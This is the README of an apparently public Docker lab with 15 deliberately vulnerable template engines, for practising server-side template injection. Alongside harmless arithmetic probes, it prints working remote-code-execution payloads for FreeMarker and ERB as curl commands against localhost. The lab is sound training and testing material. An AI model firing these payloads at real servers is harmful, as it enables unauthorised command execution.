# SSTI Test-Bed Lab

A self-contained Docker Compose lab with 15 vulnerable template engines across 6 languages. Each service accepts a raw template payload via a web form and renders it directly — no sanitisation, no sandboxing. Designed for practising Server-Side Template Injection (SSTI) detection, exploitation, and tool calibration.

---

## Engines

| Port | Engine | Language | Framework | Probe (→ 49) |
|------|--------|----------|-----------|--------------|
| 6000 | Index (this page) | — | nginx | — |
| 6001 | Jinja2 | Python | Flask | `{{7*7}}` |
| 6002 | Mako | Python | Flask | `${7*7}` |
| 6003 | Tornado | Python | Tornado | `{{7*7}}` |
| 6004 | Twig | PHP | Twig | `{{7*7}}` |
| 6005 | Smarty | PHP | Smarty | `{7*7}` |
| 6006 | FreeMarker | Java | Javalin | `${7*7}` |
| 6007 | Velocity | Java | Javalin | `${7*7}` |
| 6008 | Pebble | Java | Javalin | `{{ 7*7 }}` |
| 6009 | Thymeleaf | Java | Javalin | `[[${7*7}]]` |
| 6010 | Pug | Node.js | Express | `p #{7*7}` |
| 6011 | EJS | Node.js | Express | `<%= 7*7 %>` |
| 6012 | Nunjucks | Node.js | Express | `{{ 7*7 }}` |
| 6013 | Handlebars | Node.js | Express | `{{greeting}}` (data binding) |
| 6014 | ERB | Ruby | Sinatra | `<%= 7*7 %>` |
| 6015 | text/template | Go | net/http | `{{.user}}` (data binding) |

---

## Requirements

- Docker + Docker Compose

---

## Setup

```bash
git clone git@github.com:pwnpanda/SSTI_Testbed.git
cd SSTI_Testbed
docker compose up -d
```

First run pulls and builds all images (~5 minutes). Subsequent starts are instant.

---

## Usage

Open the index at **http://localhost:6000** for a clickable list of all services.

Each service has the same interface:
- A textarea to enter your template payload
- A **Render** button that POSTs the payload to the engine
- The raw rendered output displayed below
- A cheatsheet panel with engine-specific exploitation notes

You can also POST directly from the command line:

```bash
# Arithmetic probe — any engine (swap port and payload syntax per table above)
curl -X POST http://localhost:6001/ --data-urlencode 'payload={{7*7}}'

# FreeMarker — RCE via Execute built-in
curl -X POST http://localhost:6006/ \
  --data-urlencode 'payload=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'

# ERB — RCE via backtick
curl -X POST http://localhost:6014/ \
  --data-urlencode 'payload=<%= `id` %>'
```

Full RCE payloads for every engine are shown in the cheatsheet panel on each service's page.

---

## Stopping and starting

```bash
# Stop all containers (state preserved)
docker compose down

# Start again
docker compose up -d

# Rebuild a single service after code changes
docker compose build jinja2 && docker compose up -d jinja2
```

---

## Project structure

```
SSTI_Testbed/
├── docker-compose.yml
├── index/              # nginx index page (port 6000)
├── jinja2/             # Python / Flask (port 6001)
├── mako/               # Python / Flask (port 6002)
├── tornado/            # Python / Tornado (port 6003)
├── twig/               # PHP / Twig (port 6004)
├── smarty/             # PHP / Smarty (port 6005)
├── freemarker/         # Java / Javalin (port 6006)
├── velocity/           # Java / Javalin (port 6007)
├── pebble/             # Java / Javalin (port 6008)
├── thymeleaf/          # Java / Javalin (port 6009)
├── pug/                # Node.js / Express (port 6010)
├── ejs/                # Node.js / Express (port 6011)
├── nunjucks/           # Node.js / Express (port 6012)
├── handlebars/         # Node.js / Express (port 6013)
├── erb/                # Ruby / Sinatra (port 6014)
└── go-template/        # Go / net/http (port 6015)
```

Each service directory contains:
- `Dockerfile` — standalone, no shared base image
- The application source (`app.py`, `app.js`, `app.rb`, `main.go`, or a Maven project)
- Dependency manifest (`requirements.txt`, `package.json`, `Gemfile`, `go.mod`, or `pom.xml`)

---

## Notes

- **Intentionally vulnerable** — every service renders user input without any escaping or sandboxing. Do not expose to a network you do not control.
- Java services (FreeMarker, Velocity, Pebble, Thymeleaf) use [Javalin](https://javalin.io/) as the HTTP layer and build with Maven inside Docker — no local JDK required.
- Handlebars and Go `text/template` are logic-less / data-binding engines. They do not evaluate arbitrary expressions, so the probe confirms context injection rather than arithmetic evaluation.
- Pebble 3.x moved to the `io.pebbletemplates` groupId; imports use `io.pebbletemplates.pebble.*`.
- ERB (Sinatra) requires `rackup` as an explicit Gemfile dependency in addition to `sinatra` and `puma`.
